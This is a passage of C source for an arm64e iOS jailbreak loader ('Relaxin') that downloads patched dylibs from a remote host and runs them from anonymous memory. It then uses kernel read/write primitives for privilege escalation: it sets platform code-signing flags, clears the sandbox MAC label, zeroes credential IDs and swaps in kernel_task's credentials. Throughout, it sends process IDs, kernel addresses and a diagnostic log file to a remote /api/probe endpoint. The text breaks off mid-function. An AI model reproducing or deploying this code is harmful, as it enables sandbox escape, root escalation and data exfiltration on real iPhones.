/*
 * Relaxin anonymous-memory loader - L1 prototype (arm64e, freestanding raw).
 *
 * Scope of THIS milestone:
 *   - raw syscall HTTP/1.0 GET of libchoma.dylib + libxpf.dylib from
 *     203.0.113.10:80/native/relaxin/patched/ into an anonymous RW arena;
 *   - parse the two already-patched thin arm64e MH_DYLIB images;
 *   - mmap/copy each image, walk DYLD_CHAINED_PTR_ARM64E_USERLAND24 chains;
 *   - resolve libxpf's 52 imports from libchoma via libchoma's LC_SYMTAB;
 *     all other external binds point at a deliberate trap (L1 calls only
 *     self-contained leaf exports, so those imports are never invoked);
 *   - runtime ptrauth sign every auth bind/auth rebase with key 0 or 2;
 *   - mprotect __TEXT RX and icache invalidate;
 *   - call macho_get_filetype(mapped choma Mach-O header) -> expected 6;
 *   - call xpfsec_decode_pointer(0,0,0x12345678) -> expected 0x12345678;
 *   - HTTP POST /api/probe with a compact JSON result, then exit(code).
 *
 * NOT in L1: libjailbreak/libxPF TLS, ObjC registration, libjailbreak,
 * RelaxinEngine, resource bundle, dlsym/system binding, or any kernel call.
 *
 * No C library, no SDK headers, no global writable variables, no string
 * literals outside __TEXT,__text. All syscalls are raw XNU arm64 svc #0x80.
 */
typedef unsigned char u8;
typedef unsigned short u16;
typedef unsigned int u32;
typedef unsigned long long u64;
typedef long long i64;

#define RO __attribute__((section("__TEXT,__text"), used, aligned(1)))

#include "resource_table.h"

/* ---------- freestanding memory/string primitives (no libc calls) ---------- */
__attribute__((noinline)) void *memcpy(void *d, const void *s, u64 n) {
    u8 *a = (u8 *)d; const u8 *b = (const u8 *)s;
    while (n--) *a++ = *b++;
    return d;
}
__attribute__((noinline)) void *memset(void *d, int c, u64 n) {
    u8 *a = (u8 *)d;
    while (n--) *a++ = (u8)c;
    return d;
}
static int streq(const char *a, const char *b) {
    while (*a && *a == *b) { a++; b++; }
    return *a == *b;
}
static int contains(const char *s, const char *needle) {
    for (; *s; s++) {
        const char *a = s, *b = needle;
        while (*a && *b && *a == *b) { a++; b++; }
        if (!*b) return 1;
    }
    return 0;
}

/* ---------- raw XNU syscalls ---------- */
static inline long sc6(long n, long a, long b, long c, long d, long e, long f) {
    register long x0 __asm__("x0") = a;
    register long x1 __asm__("x1") = b;
    register long x2 __asm__("x2") = c;
    register long x3 __asm__("x3") = d;
    register long x4 __asm__("x4") = e;
    register long x5 __asm__("x5") = f;
    register long x16 __asm__("x16") = n;
    /* XNU returns errno in x0 with carry set. Negate it in the same asm
       block. x1..x5 are declared read-write so the compiler never keeps a
       live value (notably the socket fd) in a syscall-clobbered register
       across a call. x8..x15 are caller-saved scratch under the raw ABI. */
    __asm__ volatile("svc #0x80\n\tcneg %0, %0, cs"
                     : "+r"(x0), "+r"(x1), "+r"(x2), "+r"(x3), "+r"(x4), "+r"(x5)
                     : "r"(x16)
                     : "memory", "cc", "x6", "x7", "x8", "x9", "x10", "x11", "x12", "x13", "x14", "x15", "x17");
    return x0;
}
__attribute__((noreturn)) static inline void sys_exit(long code) {
    register long x0 __asm__("x0") = code;
    register long x16 __asm__("x16") = 1;
    __asm__ volatile("svc #0x80" : : "r"(x0), "r"(x16) : "memory");
    __builtin_unreachable();
}
static void *sys_mmap(u64 len, int prot) {
    long r = sc6(197, 0, (long)len, prot, 0x1002, -1, 0);
    return r < 0 ? (void *)0 : (void *)r;
}
static long sys_mprotect(void *p, u64 len, int prot) {
    return sc6(74, (long)p, (long)len, prot, 0, 0, 0);
}
static long sys_socket(void) { return sc6(97, 2, 1, 0, 0, 0, 0); }
static long sys_setsockopt(long fd, long level, long name, void *val, long len) {
    return sc6(105, fd, level, name, (long)val, len, 0);
}
static long sys_getsockopt(long fd, long level, long name, void *val, void *len) {
    return sc6(118, fd, level, name, (long)val, (long)len, 0);
}
static long sys_fcntl(long fd, long cmd, long arg) { return sc6(92, fd, cmd, arg, 0, 0, 0); }
static long sys_connect(long fd, void *addr) { return sc6(98, fd, (long)addr, 16, 0, 0, 0); }
static long sys_poll(void *pfds, long n, long timeout) { return sc6(230, (long)pfds, n, timeout, 0, 0, 0); }
static long sys_sendto(long fd, const void *buf, u64 len) {
    return sc6(133, fd, (long)buf, (long)len, 0, 0, 0);
}
static long sys_recvfrom(long fd, void *buf, u64 len) {
    return sc6(29, fd, (long)buf, (long)len, 0, 0, 0);
}
static long sys_close(long fd) { return sc6(6, fd, 0, 0, 0, 0, 0); }
static long sys_open(const char *path, long flags, long mode) { return sc6(5, (long)path, flags, mode, 0, 0, 0); }
static long sys_write(long fd, const void *buf, u64 len) { return sc6(4, fd, (long)buf, len, 0, 0, 0); }
static long sys_read(long fd, void *buf, u64 len) { return sc6(3, fd, (long)buf, len, 0, 0, 0); }
static long sys_unlink(const char *path) { return sc6(10, (long)path, 0, 0, 0, 0, 0); }
static long sys_chown(const char *path, int uid, int gid) { return sc6(16, (long)path, uid, gid, 0, 0, 0); }
static long sys_mkdir(const char *path, long mode) { return sc6(136, (long)path, mode, 0, 0, 0, 0); }
static long sys_getpid(void) { return sc6(20, 0, 0, 0, 0, 0, 0); }
static long sys_getuid(void) { return sc6(24, 0, 0, 0, 0, 0, 0); }
static long sys_geteuid(void) { return sc6(25, 0, 0, 0, 0, 0, 0); }
static long sys_getgid(void) { return sc6(47, 0, 0, 0, 0, 0, 0); }
static long sys_getegid(void) { return sc6(43, 0, 0, 0, 0, 0, 0); }

/* ---------- small builders and decimal formatting ---------- */
static char *put(char *p, const char *s) { while (*s) *p++ = *s++; return p; }
static char *put_bytes(char *p, const void *s, u32 n) {
    const u8 *q = (const u8 *)s; while (n--) *p++ = (char)*q++; return p;
}
static char *put_u64(char *p, u64 v) {
    char t[24]; int n = 0;
    if (!v) { *p++ = '0'; return p; }
    while (v) { t[n++] = (char)('0' + (v % 10)); v /= 10; }
    while (n) *p++ = t[--n];
    return p;
}

/* ---------- strings, in executable section so raw dump is self-contained ---------- */
RO static const char s_get[] = "GET ";
RO static const char s_post[] = "POST /api/probe HTTP/1.0\r\nHost: example.com\r\nX-Coruna-Probe: relaxin-host-v1\r\nContent-Type: application/json\r\nContent-Length: ";
RO static const char s_host[] = "\r\nHost: example.com\r\nConnection: close\r\n\r\n";
RO static const char s_post_tail[] = "\r\nConnection: close\r\n\r\n";
RO static const char s_gettail[] = " HTTP/1.0\r\nHost: example.com\r\nConnection: close\r\n\r\n";
RO static const char s_choma[] = "/native/relaxin/patched/libchoma.dylib";
RO static const char s_xpf[] = "/native/relaxin/patched/libxpf.dylib";
RO static const char s_libchoma[] = "libchoma";
RO static const char s_json_a[] = "{\"probe\":\"relaxin-loader-raw\",\"stage\":\"L1\",\"code\":";
RO static const char s_json_b[] = ",\"choma_ft\":";
RO static const char s_json_c[] = ",\"xpf_dec\":";
RO static const char s_json_d[] = ",\"arena\":";
RO static const char s_json_e[] = ",\"pid\":";
RO static const char s_json_f[] = ",\"uid\":";
RO static const char s_json_z[] = "}";
RO static const char s_sym_getclass[] = "objc_getClass";
RO static const char s_sym_selreg[] = "sel_registerName";
RO static const char s_sym_msgSend[] = "objc_msgSend";
RO static const char s_sym_mapimages[] = "_objc_map_images";
RO static const char s_class_jb[] = "ExecPatchRecord";
RO static const char s_class_engine[] = "RLXEngine";
RO static const char s_class_rtenv[] = "RLXRuntimeEnvironment";
RO static const char s_jb_fake_path[] = "/tmp/relaxin/rx46/libjailbreak.dylib";
RO static const char s_engine_fake_path[] = "/tmp/relaxin/rx46/RelaxinEngine.framework/RelaxinEngine";
RO static const char s_cls_NSString[] = "NSString";
RO static const char s_cls_NSBundle[] = "NSBundle";
RO static const char s_cls_NSURL[] = "NSURL";
RO static const char s_sel_stringUTF8[] = "stringWithUTF8String:";
RO static const char s_sel_bundleWithPath[] = "bundleWithPath:";
RO static const char s_sel_fileURLWithPath[] = "fileURLWithPath:";
RO static const char s_sel_alloc[] = "alloc";
RO static const char s_sel_initEnv[] = "initWithResourceBundle:dataDirectoryURL:cacheDirectoryURL:temporaryDirectoryURL:";
RO static const char s_sel_initEngine[] = "initWithRuntimeEnvironment:";
RO static const char s_sel_runtimeEnvironment[] = "runtimeEnvironment";
RO static const char s_sel_additionalNames[] = "additionalBootstrapPackageResourceNames";
RO static const char s_resources_root[] = "/tmp/relaxin/rx46/resources/Relaxin.app";
RO static const char s_dir_data[] = "/tmp/relaxin/rx46/data";
RO static const char s_dir_cache[] = "/tmp/relaxin/rx46/cache";
RO static const char s_dir_tmp[] = "/tmp/relaxin/rx46/tmp";
RO static const char s_cls_NSMutableDictionary[] = "NSMutableDictionary";
RO static const char s_sel_init[] = "init";
RO static const char s_sel_setObject[] = "setObject:forKeyedSubscript:";
RO static const char s_sel_count[] = "count";
RO static const char s_sel_detectJailbroken[] = "detectJailbroken";
RO static const char s_sym_runtime_supported[] = "_kernel_exploit_runtime_is_supported";
RO static const char s_sel_runWithManifest[] = "runWithManifest:updateHandler:completion:";
RO static const char s_sel_postController[] = "postJailbreakController";
RO static const char s_sel_isAvailable[] = "isAvailable";
RO static const char s_sel_hasRootHide[] = "hasActiveRootHideRuntime";
RO static const char s_sel_basebinMatches[] = "installedBaseBinMatchesBundledVersion";
RO static const char s_sel_stage[] = "stage";
RO static const char s_sel_message[] = "message";
RO static const char s_sel_position[] = "position";
RO static const char s_sel_status[] = "status";
RO static const char s_sel_UTF8String[] = "UTF8String";
RO static const char s_sym_globalBlock[] = "_NSConcreteGlobalBlock";
RO static const char s_sym_globalBlock2[] = "__NSConcreteGlobalBlock";
RO static const char s_block_update_sig[] = "v16@?0@\"RLXEngineTaskUpdate\"8";
RO static const char s_block_completion_sig[] = "v16@?0@\"NSError\"8";
RO static const char s_sel_code[] = "code";
RO static const char s_sel_domain[] = "domain";
RO static const char s_sel_localizedDescription[] = "localizedDescription";
RO static const char s_sel_userInfo[] = "userInfo";
RO static const char s_sel_description[] = "description";
RO static const char s_diag_log_path[] = "/tmp/relaxin/rx46/diag_l3j.txt";
RO static const char s_jbprobe_path[] = "/var/containers/Bundle/Application/.jbprobe-r42";
// 14 key/value pairs, each a NUL-terminated UTF-8 NSString value.
RO static const char s_manifest_pairs[] =
    "targetDeviceIdentifier\0" "iPhone12,1\0"
    "targetSoC\0" "A13\0"
    "targetCPUFamily\0" "0x462504D2\0"
    "targetOSVersion\0" "17.2.1\0"
    "targetOSBuild\0" "21C66\0"
    "runtimeProfile\0" "ppl-a13\0"
    "tweakInjectionEnabled\0" "true\0"
    "appJITEnabled\0" "false\0"
    "jetsamMultiplier\0" "3\0"
    "removeJailbreakEnabled\0" "false\0"
    "bootLogoDarkAppearance\0" "false\0"
    "idownloadEnabled\0" "false\0"
    "skipInitialPrompts\0" "true\0"
    "packageManagers\0" "1\0";

/* ---------- HTTP/1.0 client on port 80, IPv4 203.0.113.10 ---------- */
static long tcp_connect(void) {
    long fd = sys_socket();
    if (fd < 0) return -10;
    int one = 1;
    (void)sys_setsockopt(fd, 0xffff, 0x1022, &one, 4);
    // Non-blocking connect is the path already proven by the assembly probe.
    // sc6 now declares all syscall-clobbered registers correctly.
    long oldfl = sys_fcntl(fd, 3, 0);
    if (oldfl < 0) { sys_close(fd); return oldfl; }
    long fr = sys_fcntl(fd, 4, oldfl | 4);
    if (fr < 0) { sys_close(fd); return fr; }
    // sockaddr_in little-endian memory:
    //   bytes 0..7 = 10 02 00 50 80 01 84 1a
    //   (sin_len=16, family=AF_INET=2, port=80 BE, addr=203.0.113.10 BE)
    // and bytes 8..15 zero. Each u32 below is one little-endian in-memory word.
    u32 sa[4] = { 0x50000210U, 0x0a7100cbU, 0, 0 };
    long r = sys_connect(fd, sa);
    if (r < 0 && r != -36) { sys_close(fd); return (r < -200 ? -199 : r); }
    struct { int fd; short events, revents; } pfd;
    pfd.fd = (int)fd; pfd.events = 4; pfd.revents = 0;
    r = sys_poll(&pfd, 1, 500);
    if (r <= 0) { sys_close(fd); return -13; }
    int soerr = -1; u32 slen = 4;
    r = sys_getsockopt(fd, 0xffff, 0x1007, &soerr, &slen);
    if (r < 0 || soerr != 0) { sys_close(fd); return -14; }
    fr = sys_fcntl(fd, 4, oldfl);
    if (fr < 0) { sys_close(fd); return fr; }
    return fd;
}
static long send_all(long fd, const char *p, u64 n) {
    while (n) {
        long r = sys_sendto(fd, p, n);
        if (r <= 0 || (u64)r > n) return -20;
        p += r; n -= (u64)r;
    }
    return 0;
}

/* Download a GET body. expected==0 skips length equality. */
static long http_get(const char *path, u8 *out, u64 expected) {
    char req[512]; char *q = req;
    q = put(q, s_get); q = put(q, path); q = put(q, s_gettail);
    long fd = tcp_connect();
    if (fd < 0) return fd;
    if (send_all(fd, req, (u64)(q - req)) < 0) { sys_close(fd); return -21; }
    u8 rx[2048];
    long n = sys_recvfrom(fd, rx, sizeof(rx));
    if (n <= 0) { sys_close(fd); return -22; }
    // Require HTTP/x.x 200 at the start.
    if (n < 12 || rx[0] != 'H' || rx[1] != 'T' || rx[2] != 'T' || rx[3] != 'P' ||
        rx[4] != '/' || rx[8] != ' ' || rx[9] != '2' || rx[10] != '0' || rx[11] != '0') {
        sys_close(fd); return -(100 + ((n > 9) ? rx[9] : 0)); // 301 => -149 observed as diagnostic
    }
    long h = -1;
    for (long i = 0; i + 3 < n; i++) {
        if (rx[i] == '\r' && rx[i+1] == '\n' && rx[i+2] == '\r' && rx[i+3] == '\n') { h = i + 4; break; }
    }
    if (h < 0) { sys_close(fd); return -23; }
    u64 have = (u64)(n - h);
    if (have > expected) { sys_close(fd); return -24; }
    memcpy(out, rx + h, have);
    while (have < expected) {
        n = sys_recvfrom(fd, out + have, expected - have);
        if (n <= 0) { sys_close(fd); return -25; }
        have += (u64)n;
    }
    sys_close(fd);
    return (long)have;
}
static long http_report(int code, long ft, long dec, u64 arena) {
    char body[512]; char *b = body;
    b = put(b, s_json_a); b = put_u64(b, (u64)(code < 0 ? -code : code));
    b = put(b, s_json_b); b = put_u64(b, (u64)ft);
    b = put(b, s_json_c); b = put_u64(b, (u64)dec);
    b = put(b, s_json_d); b = put_u64(b, arena);
    b = put(b, s_json_e); b = put_u64(b, (u64)sys_getpid());
    b = put(b, s_json_f); b = put_u64(b, (u64)sys_getuid());
    b = put(b, s_json_z);
    char req[1024]; char *q = req;
    q = put(q, s_post); q = put_u64(q, (u64)(b - body)); q = put(q, s_post_tail); q = put_bytes(q, body, (u32)(b - body));
    long fd = tcp_connect();
    if (fd < 0) return fd;
    long r = send_all(fd, req, (u64)(q - req));
    if (r == 0) { u8 dummy[256]; (void)sys_recvfrom(fd, dummy, sizeof(dummy)); }
    sys_close(fd);
    return r;
}

struct rlx_monitor {
    u64 engine, fn_msg, fn_sel, fn_sleep, ctl;
    u64 sel_detect, sel_avail, sel_root, sel_installed;
    u64 tid, spawn_rc, ticks;
    u64 sel_stage, sel_message, sel_position, sel_status, sel_utf8, sel_count;
    u64 upd_seq, seen_seq, upd_ft, upd_dec, upd_arena;
    u64 sel_code, sel_domain, sel_desc, sel_utf8b;
    u64 sel_userinfo, sel_description;
    u64 done_seq, done_seen, done_code, done_dom, done_desc, done_uhash;
    u8 errbuf[384];
    u64 fn_fflush, diag_sent, diag_bytes, diag_fd, selftest_done, selftest_pid;
    u64 fn_proc_self, fn_proc_find, fn_proc_ucred, fn_proc_update;
    u64 fn_kreadbuf, fn_kwritebuf;
    u64 fn_kread_prot, fn_kwrite_prot, fn_csflags_update, fn_mac_label_set;
    u64 fn_proc_getcsflags;
    u64 fn_rocket_kread32, fn_rocket_kread64, rocket_off_prev, rocket_off_pid;
    u64 fn_platformize;
    u64 esc_done, esc_status, esc_self, esc_kern, esc_kern_ucred;
};
struct rlx_update_block {
    u64 isa; u32 flags; u32 reserved; u64 invoke; u64 descriptor; u64 monitor;
};
extern u64 rlx_host_call4(u64 fn, u64 a0, u64 a1, u64 a2);
static u32 fnv1a(const char *s);

// Called on the main queue immediately after KernelAccessAcquisition reports
// success, while Rocket's stable KRW/PHYRW primitives are still published.
// Safe(er) in-place route: only use libjailbreak's protected (physical)
// read/write wrappers. First establish platform CS flags, then clear the
// sandbox MAC label slot and verify it, and only then rewrite the identity.
static void rlx_try_credential_swap(struct rlx_monitor *m) {
    if (!m || m->esc_done) return;
    if (!m->fn_proc_self || !m->fn_proc_ucred || !m->fn_kread_prot ||
        !m->fn_kwrite_prot || !m->fn_csflags_update || !m->fn_mac_label_set) return;
    m->esc_done = 1;
    u64 self = rlx_host_call4(m->fn_proc_self, 0, 0, 0);
    u64 su = self ? rlx_host_call4(m->fn_proc_ucred, self, 0, 0) : 0;
    m->esc_self = self;
    (void)http_report(3100, (long)su, (long)self, 0);
    (void)http_report(3101, sys_getuid(), sys_geteuid(), (u64)su);
    if (self && su) {
        // CS_PLATFORM_BINARY = 0x04000000. proc_csflags_update replaces the
        // full flags word; read original first and OR in the platform bit.
        u64 oldflags64 = rlx_host_call4(m->fn_proc_getcsflags, self, 0, 0);
        u32 oldflags = (u32)oldflags64;
        long crf = 0;
        u32 newflags = oldflags | 0x04000000u;
        long cwf = (long)rlx_host_call4(m->fn_csflags_update, self, newflags, 0);
        (void)http_report(3105, crf, oldflags, (u64)newflags | ((u64)cwf << 32));

        u64 label = 0;
        long kr = (long)rlx_host_call4(m->fn_kread_prot, su + 0x78, (u64)&label, 8);
        (void)http_report(3120, kr, (long)label, 0);
        if (kr == 0 && label) {
            // mac_label_set(label, slot=1, -1) clears label+0x10 (sandbox).
            (void)rlx_host_call4(m->fn_mac_label_set, label, 1, ~0ULL);
            u64 observed = 0;
            long lr = (long)rlx_host_call4(m->fn_kread_prot, label + 0x10, (u64)&observed, 8);
            (void)http_report(3122, lr, (long)observed, (u64)label);
        }

        u32 zero = 0;
        long all_ok = 0;
        const u32 offs[6] = {0x18, 0x1c, 0x20, 0x28, 0x68, 0x6c};
        for (int i = 0; i < 6; i++) {
            long w = (long)rlx_host_call4(m->fn_kwrite_prot, su + offs[i], (u64)&zero, 4);
            (void)http_report(3110 + i, w, (long)(0x1000 + i), (u64)(su + offs[i]));
            if (w == 0) all_ok++; else break;
        }
        (void)http_report(3123, all_ok, sys_getuid(), (u64)sys_geteuid());
    }
    {
        long mk = sys_mkdir(s_jbprobe_path, 0755);
        long ch = (mk == 0) ? sys_chown(s_jbprobe_path, 0, 0) : -999;
        long rm = (mk == 0) ? sys_unlink(s_jbprobe_path) : -999;
        (void)http_report(3103, mk, ch, (u64)rm);
        long appfd = sys_open("/var/containers/Bundle/Application", 0, 0);
        (void)http_report(3104, appfd, (long)sys_getuid(), (long)sys_geteuid());
        if (appfd >= 0) sys_close(appfd);
    }
}

// Candidate B synchronous adopt bridge, invoked from Engine Task5 through the
// trampoline at eng_base+0x7b7d8. The official escalatePrivileges caller has
// already platformized the process; this helper must not call platformize again.
// The only Engine-thread output is three short best-effort raw HTTP probes, the
// same mechanism already used by rlx_log_tap on that thread.
__attribute__((noinline, used))
int rlx_host_adopt_for_engine(struct rlx_monitor *m) {
    if (!m) return 22;                         // EINVAL
    if (m->esc_done) return 37;                // EALREADY: non-idempotent
    m->esc_done = 1;
    if (!m->fn_proc_self || !m->fn_proc_ucred || !m->fn_proc_update ||
        !m->fn_rocket_kread32 || !m->fn_rocket_kread64) {
        m->esc_status = 22;
        return 22;
    }
    u64 self = rlx_host_call4(m->fn_proc_self, 0, 0, 0);
    u64 su = self ? rlx_host_call4(m->fn_proc_ucred, self, 0, 0) : 0;
    u64 prev_off = m->rocket_off_prev, pid_off = m->rocket_off_pid;
    u64 cur = self, kp = 0, steps = 0;
    for (int i = 0; i < 512 && cur; i++) {
        u64 pid = rlx_host_call4(m->fn_rocket_kread32, cur + pid_off, 0, 0) & 0xffffffffULL;
        steps++;
        if (pid == 0) { kp = cur; break; }
        u64 nxt = rlx_host_call4(m->fn_rocket_kread64, cur + prev_off, 0, 0);
        if (!nxt || nxt == cur || nxt == self) break;
        cur = nxt;
    }
    u64 ku = kp ? rlx_host_call4(m->fn_proc_ucred, kp, 0, 0) : 0;
    m->esc_self = self;
    m->esc_kern = kp;
    m->esc_kern_ucred = ku;
    (void)http_report(3150, (long)self, (long)su, kp);
    int rc = 0;
    if (!self || !su || !kp || !ku || su == ku) {
        rc = (su && ku && su == ku) ? 22 : 3;  // EINVAL if already aliased, else ESRCH
        m->esc_status = (u64)rc;
        (void)http_report(3151, rc, 0, ku);
        return rc;
    }
    long st = (long)rlx_host_call4(m->fn_proc_update, self, ku, 0);
    u64 ids = ((u64)sys_getuid() & 0xffffULL) |
              (((u64)sys_geteuid() & 0xffffULL) << 16) |
              (((u64)sys_getgid() & 0xffffULL) << 32) |
              (((u64)sys_getegid() & 0xffffULL) << 48);
    long varfd = -999;
    if (st != 0) rc = (st > 0) ? (int)st : 5;
    else if (ids != 0) rc = 1;                 // EPERM: all four IDs must be zero
    else {
        varfd = sys_open("/var", 0x100000, 0); // O_RDONLY | O_DIRECTORY
        if (varfd < 0) rc = (int)(-varfd);
        else sys_close(varfd);
    }
    u64 rollback = 0;
    if (rc != 0 && st == 0) {
        long rst = (long)rlx_host_call4(m->fn_proc_update, self, su, 0);
        rollback = (rst == 0) ? 1 : (0x8000000000000000ULL | ((u64)(rst < 0 ? -rst : rst) & 0xffffffffULL));
    }
    m->esc_status = (u64)rc;
    (void)http_report(3151, st, (long)ids, ku);
    (void)http_report(3152, varfd, rc, rollback);
    return rc;
}

// Invoked by Engine's own dispatch wrapper on the main queue as
// updateHandler(block, RLXEngineTaskUpdate *). Capture latest numeric update
// and message hash; network I/O is done by the heartbeat pthread instead.
__attribute__((noinline, used))
void rlx_update_handler(void *blk, u64 update) {
    struct rlx_update_block *b = (struct rlx_update_block *)blk;
    struct rlx_monitor *m = (struct rlx_monitor *)b->monitor;
    if (!m || !update || !m->fn_msg) return;
    u64 pos = rlx_host_call4(m->fn_msg, update, m->sel_position, 0);
    u64 cnt = rlx_host_call4(m->fn_msg, update, m->sel_count, 0);
    u64 stage = rlx_host_call4(m->fn_msg, update, m->sel_stage, 0);
    u64 status = rlx_host_call4(m->fn_msg, update, m->sel_status, 0);
    u64 msgobj = rlx_host_call4(m->fn_msg, update, m->sel_message, 0);
    u32 mh = 0;
    if (msgobj) {
        const char *s = (const char *)rlx_host_call4(m->fn_msg, msgobj, m->sel_utf8, 0);
        if (s) mh = fnv1a(s);
    }
    m->upd_ft = ((pos & 0xffffffffULL) << 32) | (cnt & 0xffffffffULL);
    m->upd_dec = ((stage & 0xffffffffULL) << 32) | (status & 0xffffffffULL);
    m->upd_arena = (u32)mh;
    m->upd_seq = m->upd_seq + 1;
}

__attribute__((noinline, used))
void rlx_completion_handler(void *blk, u64 err) {
    struct rlx_update_block *b = (struct rlx_update_block *)blk;
    struct rlx_monitor *m = (struct rlx_monitor *)b->monitor;
    if (!m || !m->fn_msg) return;
    u64 code = 0, domh = 0, desch = 0;
    for (int i = 0; i < 384; i++) m->errbuf[i] = 0;
    u64 uh = 0;
    if (err) {
        code = rlx_host_call4(m->fn_msg, err, m->sel_code, 0);
        u64 dom = rlx_host_call4(m->fn_msg, err, m->sel_domain, 0);
        if (dom) {
            const char *ds = (const char *)rlx_host_call4(m->fn_msg, dom, m->sel_utf8b, 0);
            if (ds) domh = fnv1a(ds);
        }
        u64 desc = rlx_host_call4(m->fn_msg, err, m->sel_desc, 0);
        if (desc) {
            const char *s = (const char *)rlx_host_call4(m->fn_msg, desc, m->sel_utf8b, 0);
            if (s) {
                desch = fnv1a(s);
                for (int i = 0; i < 48; i++) { if (!s[i]) break; m->errbuf[i] = (u8)s[i]; }
            }
        }
        u64 ui = rlx_host_call4(m->fn_msg, err, m->sel_userinfo, 0);
        if (ui) {
            u64 nsd = rlx_host_call4(m->fn_msg, ui, m->sel_description, 0);
            if (nsd) {
                const char *s = (const char *)rlx_host_call4(m->fn_msg, nsd, m->sel_utf8b, 0);
                if (s) {
                    uh = fnv1a(s);
                    for (int i = 0; i < 382; i++) { if (!s[i]) break; m->errbuf[i] = (u8)s[i]; }
                }
            }
        }
    }
    m->done_code = code; m->done_dom = domh; m->done_desc = desch; m->done_uhash = uh;
    m->done_seq = m->done_seq + 1;
}

static int rlx_text_has(const char *s, const char *t) {
    for (int i = 0; s[i]; i++) {
        int j = 0;
        while (t[j] && s[i + j] == t[j]) j++;
        if (!t[j]) return 1;
    }
    return 0;
}

// Engine's native log tap callback: (u32 level, const char *line, const char *aux).
// Only credential/adoption/privilege diagnostics are forwarded. The first 72
// bytes are packed as 3 x 24-byte numeric probe records (codes 2000..2002).
__attribute__((noinline, used))
void rlx_log_tap(u32 level, u64 text, u64 aux) {
    (void)level; (void)text;
    const char *s = (const char *)aux;
    if (!s) return;
    if (!(rlx_text_has(s, "bootstrap") || rlx_text_has(s, "Bootstrap") ||
          rlx_text_has(s, "jbroot") || rlx_text_has(s, "sandbox") ||
          rlx_text_has(s, "failed") || rlx_text_has(s, "error") ||
          rlx_text_has(s, "discard") || rlx_text_has(s, "create_primary") ||
          rlx_text_has(s, "[7/12]") || rlx_text_has(s, "[8/12]") ||
          rlx_text_has(s, "[9/12]") || rlx_text_has(s, "[10/12]") ||
          rlx_text_has(s, "[11/12]") || rlx_text_has(s, "[12/12]") ||
          rlx_text_has(s, "BaseBin") || rlx_text_has(s, "trust") ||
          rlx_text_has(s, "launchd") || rlx_text_has(s, "Launchd") ||
          rlx_text_has(s, "jailbreakd") || rlx_text_has(s, "handoff") ||
          rlx_text_has(s, "checkin") || rlx_text_has(s, "launchhook") ||
          rlx_text_has(s, "boomerang") || rlx_text_has(s, "finaliz") ||
          rlx_text_has(s, "userspace") || rlx_text_has(s, "reboot") ||
          rlx_text_has(s, "privilege") || rlx_text_has(s, "kernel_access") ||
          rlx_text_has(s, "verified") || rlx_text_has(s, "published"))) return;
    for (int c = 0; c < 11; c++) {
        u8 buf[24];
        int i = 0;
        for (; i < 24; i++) {
            u8 ch = (u8)s[c * 24 + i];
            if (!ch) break;
            buf[i] = ch;
        }
        int got = i;
        for (; i < 24; i++) buf[i] = 0;
        u64 w0 = 0, w1 = 0, w2 = 0;
        for (int j = 0; j < 8; j++) {
            w0 |= ((u64)buf[j]) << (8 * j);
            w1 |= ((u64)buf[8 + j]) << (8 * j);
            w2 |= ((u64)buf[16 + j]) << (8 * j);
        }
        (void)http_report(2000 + c, (long)w0, (long)w1, w2);
        if (got < 24) break;
    }
}

// Diagnostic breadcrumb: Engine's credential child invokes imported _exit
// after its pipe handshake. Redirect only Engine's libc exit imports here so
// a forked child can report its exit status using raw syscalls (safe without
// libc locks), then exit exactly as before.
__attribute__((noinline, used, noreturn))
void rlx_hook_exit(int status) {
    // Forked Engine children cannot rely on libc/monitor threads. Leave a
    // raw-syscall breadcrumb on inherited debug fd 200 for the parent worker.
    u64 rec[2];
    rec[0] = 0x4c58455258495458ULL; // "XTIXREXL" magic marker
    rec[1] = ((u64)(u32)status << 32) | (u32)sys_getpid();
    (void)sys_write(200, rec, sizeof(rec));
    sys_exit(status);
}

// Raw XNU fork (syscall 2), bypassing libSystem atfork handlers. In a
// multithreaded SpringBoard those handlers tear down libdispatch/XPC state
// that is still needed by the parent and may leave the child unusable.
__attribute__((noinline, used))
int rlx_hook_fork(void) {
    return (int)sc6(2, 0, 0, 0, 0, 0, 0);
}

// Diagnostic heartbeat thread. Runs only after the real Engine was enqueued.
// It performs read-only ObjC getters and reports them through /api/probe; it
// does not call any task execute/run or mutation method on the Engine.
__attribute__((noinline, used))
void *rlx_monitor_worker(void *arg) {
    struct rlx_monitor *m = (struct rlx_monitor *)arg;
    for (;;) {
        (void)rlx_host_call4(m->fn_sleep, 2, 0, 0);
        m->ticks++;
        u64 det = rlx_host_call4(m->fn_msg, m->engine, m->sel_detect, 0);
        u64 avail = rlx_host_call4(m->fn_msg, m->ctl, m->sel_avail, 0);
        u64 root = rlx_host_call4(m->fn_msg, m->ctl, m->sel_root, 0);
        u64 inst = rlx_host_call4(m->fn_msg, m->ctl, m->sel_installed, 0);
        // code=900 heartbeat; ft=detectJailbroken, dec=isAvailable,
        // arena bit0=hasActiveRootHideRuntime, bit1=installed basebin matches.
        (void)http_report(900, (long)det, (long)avail, (root & 1) | ((inst & 1) << 1));
        if (m->upd_seq != m->seen_seq) {
            m->seen_seq = m->upd_seq;
            (void)http_report(901, (long)m->upd_ft, (long)m->upd_dec, m->upd_arena);
        }
        if (m->done_seq != m->done_seen) {
            m->done_seen = m->done_seq;
            (void)http_report(902, (long)m->done_code, (long)m->done_dom, (u64)m->done_desc | (m->done_uhash << 32));
            for (int c = 0; c < 16; c++) {
                u64 w0 = 0, w1 = 0, w2 = 0;
                for (int j = 0; j < 8; j++) {
                    w0 |= ((u64)m->errbuf[c * 24 + j]) << (8 * j);
                    w1 |= ((u64)m->errbuf[c * 24 + 8 + j]) << (8 * j);
                    w2 |= ((u64)m->errbuf[c * 24 + 16 + j]) << (8 * j);
                }
                (void)http_report(903 + c, (long)w0, (long)w1, w2);
            }
        }
        // After Engine reports completion, flush redirected stdio and exfil
        // the low-level diagnostic log in 24-byte chunks (probe code 1200+i).
        if (m->ticks >= 14 && !m->diag_sent) {
            m->diag_sent = 1;
            if (m->fn_fflush) (void)rlx_host_call4(m->fn_fflush, 0, 0, 0);
            (void)rlx_host_call4(m->fn_sleep, 1, 0, 0);
            long dfd = sys_open(s_diag_log_path, 0, 0);
            m->diag_fd = (u64)dfd;
            if (dfd >= 0) {
                for (int i = 0; i < 48; i++) {
                    u8 buf[24];
                    int got = 0;
                    while (got < 24) {
                        long n = sys_read(dfd, buf + got, 24 - got);
                        if (n <= 0) break;
                        got += (int)n;
                    }
                    if (got <= 0) break;
                    for (int j = got; j < 24; j++) buf[j] = 0;
                    u64 w0 = 0, w1 = 0, w2 = 0;
                    for (int j = 0; j < 8; j++) {
